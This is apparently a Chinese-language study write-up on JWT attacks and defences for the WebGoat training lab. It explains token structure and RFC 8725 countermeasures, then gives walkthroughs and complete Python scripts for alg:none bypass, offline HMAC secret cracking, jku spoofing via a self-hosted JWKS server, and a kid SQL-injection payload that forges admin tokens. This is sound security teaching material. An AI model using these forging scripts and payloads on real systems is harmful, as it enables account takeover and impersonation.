# A7 - JWT Token（JSON Web Token 攻擊與防禦）

## 核心概念

### 1. JWT 的基本結構與運作機制

**JSON Web Token（JWT）** 是一種無狀態（Stateless）的身分驗證憑證，由兩個小數點（`.`）分隔成三個獨立的 Base64URL 編碼區段：

$$\text{Header（標頭）}.\text{Payload（載荷）}.\text{Signature（簽章）}$$

* **Header（標頭）**：宣告權杖類型與密碼學參數，例如演算法（`"alg": "HS256"` 或 `"RS256"`）、金鑰編號（`"kid"`）或公鑰網址（`"jku"`）。
* **Payload（載荷）**：存放使用者身分與時間戳記等聲明（Claims），例如 `sub`、`username`、`Role`、`iat`（簽發時間）、`exp`（過期時間）。
* **Signature（簽章）**：將 `Base64URL(Header) + "." + Base64URL(Payload)` 連同密鑰進行雜湊運算後的二進位結果，用來確保前兩段資料在傳輸過程中**未被竄改**。

> **核心觀念釐清（編碼 $\neq$ 加密）**：標準的 JWT（嚴格稱為 JWS）僅進行 **Base64URL 編碼**，任何人都能直接解碼檢視裡面的明文內容，因此**絕不能在 Payload 存放密碼或機密個資**（若需保密必須改用具備加密功能的 **JWE**）。此外，解碼時必須將三段分開處理；若把包含 `.` 與二進位簽章的整串 Token 一起解碼，會導致位元錯位與亂碼。

---

### 2. 兩種主流簽章架構對比

| 比較維度 | 對稱加密簽章（如 `HS256` / HMAC-SHA256） | 非對稱加密簽章（如 `RS256` / RSA-SHA256） |
| :--- | :--- | :--- |
| **金鑰數量** | 單一把共享密鑰（Secret Key） | 一對金鑰（私鑰 Private Key + 公鑰 Public Key） |
| **簽發與驗證** | 簽發者與驗證者都使用同一把密鑰進行簽名與驗章 | 只有認證伺服器持有私鑰負責簽名；各業務伺服器只需取得公鑰即可驗章 |
| **主要攻擊面** | 弱密鑰離線字典爆破、透過 `kid` 注入或路徑遍歷控制讀取到的密鑰內容 | 誘導驗證伺服器讀取攻擊者自建的公鑰（`jku` 欺騙）、演算法降級混淆（`RS256` $\rightarrow$ `HS256`） |

---

### 3. 雙權杖機制（Access Token + Refresh Token）

為了解決「無狀態 JWT 一旦簽發、在過期前無法單方面作廢」的痛點，現代系統普遍採用雙權杖架構：

* **Access Token（存取權杖）**：生命週期極短（幾十秒至幾分鐘），每次呼叫 API 時放在 `Authorization: Bearer <token>` 中。即便外洩，攻擊者的視窗期也極短。
* **Refresh Token（更新權杖）**：生命週期較長，平時不隨業務請求發送；當 Access Token 過期時，前端才攜帶它向 `/refresh` 或 `/newToken` 端點換發新的 Access Token。
* **安全盲點**：後端在換發新權杖時，若只檢查 `refresh_token` 本身是否合法，卻**沒有核對該 `refresh_token` 與過期 `access_token` 是否屬於同一位使用者**，就會引發跨帳號權杖換發漏洞。

---

### 4. JWT 漏洞演進與防禦總結（RFC 8725）

整個單元的攻擊邏輯是沿著「**繞過簽章 $\rightarrow$ 破解密鑰 $\rightarrow$ 濫用生命週期 $\rightarrow$ 操控 Header 動態取鑰參數**」層層遞進的：

1. **演算法與簽章層面**：後端過度信任 Header 裡的 `alg`，導致 `alg: none`（無簽章）被放行，或 `HS256` 採用弱密碼被離線爆破。
   * **防禦**：在後端程式碼中**寫死允許的簽章演算法**，拒絕任何非預期的 `alg`；`HS256` 密鑰長度必須達 256 bits 以上的高熵值隨機字串。
2. **權杖生命週期與業務邏輯層面**：未驗證過期時間 `exp`、未綁定雙權杖所有權、或未限制一次性操作導致重放攻擊。
   * **防禦**：強制驗證 `exp` 與 `iat`；執行換發時必須從資料庫或 Session 嚴格比對 `refresh_token` 綁定的 `user_id`。
3. **Header 動態參數層面（最危險）**：後端直接拿 Header 裡的 `jku` 網址去發起 HTTP 請求抓公鑰，或把 `kid` 直接拼接進 SQL 查詢與檔案路徑。
   * **防禦**：**禁用外部 `jku`**，改用伺服器本地靜態管理的公鑰（若必須動態抓取，需對完整 URL 做嚴格白名單比對並關閉自動重導向）；查詢資料庫金鑰必須使用**參數化查詢（Prepared Statement）**，讀取金鑰檔則需過濾路徑遍歷字元（`../`）。

---

## 實戰題目與自動化攻擊腳本

### 第 4 關：簽章演算法降級繞過（`alg: none`）

* **目標**：在不知道伺服器簽章密鑰的情況下，竄改 JWT 權限成為管理員（Admin）並重設投票結果。
* **原理**：JWT 規範為了除錯方便定義了 `"alg": "none"`（不進行任何簽章驗證）。靶場後端未限制演算法白名單，只要看到 Header 寫 `"alg": "none"`，就會直接跳過第三段簽章檢查。
* **做法**：
  1. 攔截請求並將 JWT 的 Header 與 Payload 分別進行 Base64URL 解碼。
  2. 將 Header 中的 `"alg"` 改為 `"none"`，將 Payload 中的 `"admin"` 改為 `true`。
  3. 重新進行 Base64URL 編碼後，**刪掉第三段簽章字串，但必須保留第二個小數點 `.`**（格式為 `NewHeader.NewPayload.`），送出即可通關。

---

### 第 6 關：JWT 結構解碼與聲明檢視

* **目標**：拆解現有 JWT 並確認其中的使用者身分聲明。
* **原理**：練習手動將 JWT 以 `.` 切分，理解 Base64URL 與標準 Base64 的差異（將 `-` 替換為 `+`、`_` 替換為 `/`，並補齊長度為 4 的倍數的 `=` 填充字元），確認 Payload 中儲存身分的欄位名稱（如 `username`、`Role`）。

---

### 第 8 關 & 第 11 關：弱 HMAC 密鑰離線字典爆破與過期權杖重簽（`HS256`）

* **目標**：
  * **第 8 關**：爆破 `HS256` 權杖的簽章密鑰，偽造 `Tom` 的身分重設投票。
  * **第 11 關**：驗證當後端正確開啟簽章與 `exp` 時間戳記檢查時，單純修改 Payload 會觸發 `SignatureException`；需先離線爆破出弱密鑰，再同時修改目標帳號（`"WebGoat"`）與延長 `exp` 過期時間並重新簽章。
* **原理**：由於 `Header.Payload` 與最終正確的 `Signature` 都已經明文握在手中，攻擊者無需向伺服器發送網路請求，可直接在本機利用字典檔進行高速離線 HMAC-SHA256 運算比對。
* **做法與完整自動化腳本（`crack_jwt.py`）**：
  執行指令 `python3 ~/pythontest/crack_jwt.py <原始Token>`，腳本會自動遍歷本機字典檔（`rockyou.txt`、`common.txt`）或內建常見弱密碼清單，爆出密鑰後自動修改 Payload（依關卡需求設為 `"Tom"` 或 `"WebGoat"`）與延長 `exp` 時間戳記並輸出可用新 Token：

```python
import base64, hashlib, hmac, json, os, sys, time

def b64url_decode(data):
    return base64.urlsafe_b64decode(data + '=' * (-len(data) % 4))

def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode('utf-8')

token = sys.argv[1].strip()
header_b64, payload_b64, sig_b64 = token.split('.')
signing_input = f"{header_b64}.{payload_b64}".encode('utf-8')
target_sig = b64url_decode(sig_b64)

wordlist_paths = [
    "/usr/share/wordlists/rockyou.txt",
    "/usr/share/wordlists/wfuzz/general/common.txt"
]
fallback_words = [
    "secret", "password", "123456", "admin", "webgoat", "victory",
    "business", "qwerty", "letmein", "monkey", "dragon", "baseball",
    "iloveyou", "trustno1", "sunshine", "master", "welcome", "shadow"
]

found_secret = None
for path in wordlist_paths:
    if os.path.exists(path):
        with open(path, "rb") as f:
            for line in f:
                word = line.strip()
                if hmac.compare_digest(hmac.new(word, signing_input, hashlib.sha256).digest(), target_sig):
                    found_secret = word
                    break
    if found_secret:
        break

if not found_secret:
    for w in fallback_words:
        word = w.encode('utf-8')
        if hmac.compare_digest(hmac.new(word, signing_input, hashlib.sha256).digest(), target_sig):
            found_secret = word
            break

if not found_secret:
    print("[-] 未在預設字典中找到密鑰")
    sys.exit(1)

print(f"[+] 成功爆破出密鑰 (Secret Key): {found_secret.decode('utf-8')}")

payload = json.loads(b64url_decode(payload_b64))
payload["username"] = "WebGoat"  # 第 8 關投票題請改為 "Tom"
payload["exp"] = int(time.time()) + 3600

new_payload_b64 = b64url_encode(json.dumps(payload, separators=(',', ':')).encode('utf-8'))
new_signing_input = f"{header_b64}.{new_payload_b64}".encode('utf-8')
new_sig_b64 = b64url_encode(hmac.new(found_secret, new_signing_input, hashlib.sha256).digest())

print(f"[+] 偽造完成的新 Token:\n{header_b64}.{new_payload_b64}.{new_sig_b64}")
```

---

### 第 13 關：雙權杖所有權未綁定（Refresh Token 跨帳號換發）

* **目標**：利用外洩日誌中 Tom 已過期的 `access_token`，搭配 Jerry 帳號的合法 `refresh_token`，冒充 Tom 完成結帳。
* **原理**：後端在 `/JWT/refresh/newToken` 處理換發時，僅驗證 Body 裡的 `refresh_token` 是否有效，卻未比對其與標頭 `Authorization` 裡 `access_token` 的使用者是否為同一人。
* **做法**：
  1. 從 Burp Suite `Proxy -> HTTP history` 找到網頁自動登入 Jerry 的 `/login` 回應，複製 Jerry 合法的 `refresh_token`。
  2. 將 `POST /WebGoat/JWT/refresh/newToken` 送入 Repeater，標頭放入日誌裡 Tom 已過期的 `access_token`，Body 放入 Jerry 的 `refresh_token`（`{"refresh_token": "..."}`），送出後成功換發出一張屬於 Tom 的**全新有效 `access_token`**。
  3. 將這張 Tom 的新憑證放入 `POST /WebGoat/JWT/refresh/checkout` 的 `Authorization: Bearer ...` 標頭，刪除 Body 並將 `Content-Length` 改為 `0`，確認標頭末尾留有完整空行（連按兩下 Enter）後送出通關。

---

### 第 16 關：Header `jku` 參數欺騙（自建 JWKS 公鑰伺服器）

* **目標**：刪除 Tom 的帳號（`/JWT/jku/delete?token=...`）。
* **原理**：此關卡採用 `RS256` 非對稱加密，後端驗證時會直接讀取 Header 中的 `"jku"` 網址去下載公鑰清單（`jwks.json`），且**未對網域做白名單限制**。
* **做法與完整自動化腳本（`exploit_jku.py`）**：
  執行指令 `python3 ~/pythontest/exploit_jku.py <原始Token>`，腳本會自動完成以下全套攻擊鏈：
  1. 自動取得 WSL 內網網卡 IP（供 Docker 容器跨網橋連入），並設定 `"jku": "http://<WSL_IP>:8000/jwks.json"`。
  2. 呼叫 `openssl` 生成全新的 2048-bit RSA 公私鑰對，提取公鑰模數（`n`）與指數（`e: "AQAB"`）組裝標準 `jwks.json`。
  3. 將 Payload 內的目標身分替換為 `"Tom"` 並延長 `exp` 過期時間，使用本地剛生成的**私鑰**重新計算 `RS256` 簽章。
  4. 自動在 `0.0.0.0:8000` 啟動臨時 HTTP 伺服器託管 `jwks.json`，等待 Repeater 送出偽造 Token 後供伺服器抓取驗章：

```python
import base64, http.server, json, os, socketserver, subprocess, sys, time

def b64url_decode(data):
    return base64.urlsafe_b64decode(data + '=' * (-len(data) % 4))

def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode('utf-8')

if len(sys.argv) < 2:
    print("用法: python3 ~/pythontest/exploit_jku.py <貼上原始Token>")
    sys.exit(1)

wsl_ip = subprocess.check_output(["hostname", "-I"]).decode().split()[0]
jku_url = f"http://{wsl_ip}:8000/jwks.json"

raw_token = sys.argv[1].strip()
h_b64, p_b64, _ = raw_token.split('.')
header = json.loads(b64url_decode(h_b64))
payload = json.loads(b64url_decode(p_b64))

kid = header.get("kid", "webgoat-key")
header["kid"] = kid
header["jku"] = jku_url

for key in ["username", "user", "sub"]:
    if key in payload and "jerry" in str(payload[key]).lower():
        payload[key] = "Tom"

# 更新過期時間為目前時間往後 1 小時
payload["exp"] = int(time.time()) + 3600

os.makedirs("/tmp/jku_srv", exist_ok=True)
priv_pem = "/tmp/jku_srv/priv.pem"
subprocess.run(["openssl", "genrsa", "-out", priv_pem, "2048"], stderr=subprocess.DEVNULL, check=True)

mod_out = subprocess.check_output(["openssl", "rsa", "-in", priv_pem, "-noout", "-modulus"]).decode().strip()
mod_hex = mod_out.split("=")[1]
n_b64 = b64url_encode(bytes.fromhex(mod_hex))

jwks = {
    "keys": [{
        "kty": "RSA",
        "alg": "RS256",
        "use": "sig",
        "kid": kid,
        "n": n_b64,
        "e": "AQAB"
    }]
}
with open("/tmp/jku_srv/jwks.json", "w") as f:
    json.dump(jwks, f)

new_h_b64 = b64url_encode(json.dumps(header, separators=(',', ':')).encode())
new_p_b64 = b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
signing_input = f"{new_h_b64}.{new_p_b64}".encode()

proc = subprocess.run(["openssl", "dgst", "-sha256", "-sign", priv_pem], input=signing_input, capture_output=True, check=True)
new_sig_b64 = b64url_encode(proc.stdout)
forged_token = f"{new_h_b64}.{new_p_b64}.{new_sig_b64}"

print(f"\n[+] 已設定 JKU 網址: {jku_url}")
print(f"[+] 偽造完成的未過期 Tom Token (請複製以下整串):\n\n{forged_token}\n")

os.chdir("/tmp/jku_srv")
socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("0.0.0.0", 8000), http.server.SimpleHTTPRequestHandler) as httpd:
    print("[*] 本機 JWKS 伺服器已啟動 (0.0.0.0:8000)，請到 Burp Suite 送出請求，完成後按 Ctrl+C 關閉...")
    httpd.serve_forever()
```

---

### 第 18 關：Header `kid` 參數 SQL 注入（篡改資料庫查詢回傳密鑰）

* **目標**：刪除 Tom 的帳號（`/JWT/kid/delete?token=...`）。
* **原理**：後端採用 `HS256` 對稱加密，並直接將 Header 裡的 `"kid"` 字串拼接進 HSQLDB 的 SQL 查詢中撈取密鑰（且會將撈出的字串進行 Base64 解碼後再交給 `SecretKeySpec` 初始化）。攻擊者可利用 `UNION SELECT` 強迫資料庫回傳自己指定的密鑰。
* **做法與完整自動化腳本（`exploit_kid.py`）**：
  1. 確認目標資料庫為 HSQLDB（規定 `SELECT` 必須搭配 `FROM <資料表>`），利用內建系統表 `INFORMATION_SCHEMA.SYSTEM_USERS` 構造無需依賴註解空格的閉合注入語法，將 Header 的 `"kid"` 改為：

```sql
zzz' UNION SELECT 'MTIzNDU2' FROM INFORMATION_SCHEMA.SYSTEM_USERS WHERE '1'='1
```

  *(其中 `zzz` 讓原查詢回傳空集合，`MTIzNDU2` 為密碼 `123456` 的 Base64 編碼。)*

  2. 執行指令 `python3 ~/pythontest/exploit_kid.py <原始Token>`，腳本會自動注入上述 `kid` Payload、將目標身分改為 `"Tom"` 並延長 `exp`，最後使用明文密鑰 `123456` 計算 `HS256` 簽章輸出可用 Token：

```python
import base64, hashlib, hmac, json, sys, time

def b64url_decode(data):
    return base64.urlsafe_b64decode(data + '=' * (-len(data) % 4))

def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode('utf-8')

if len(sys.argv) < 2:
    print("用法: python3 ~/pythontest/exploit_kid.py <貼上原始Token>")
    sys.exit(1)

raw_token = sys.argv[1].strip()
h_b64, p_b64, _ = raw_token.split('.')
header = json.loads(b64url_decode(h_b64))
payload = json.loads(b64url_decode(p_b64))

# 使用 HSQLDB 系統表進行完整閉合的 UNION SELECT（MTIzNDU2 為 123456 的 Base64）
header["kid"] = "zzz' UNION SELECT 'MTIzNDU2' FROM INFORMATION_SCHEMA.SYSTEM_USERS WHERE '1'='1"

for key in ["username", "user", "sub"]:
    if key in payload and "jerry" in str(payload[key]).lower():
        payload[key] = "Tom"
payload["exp"] = int(time.time()) + 3600

new_h_b64 = b64url_encode(json.dumps(header, separators=(',', ':')).encode())
new_p_b64 = b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
signing_input = f"{new_h_b64}.{new_p_b64}".encode()

sig = hmac.new(b"123456", signing_input, hashlib.sha256).digest()
forged_token = f"{new_h_b64}.{new_p_b64}.{b64url_encode(sig)}"

print(f"\n[+] 偽造完成的 Tom Token:\n\n{forged_token}\n")
```
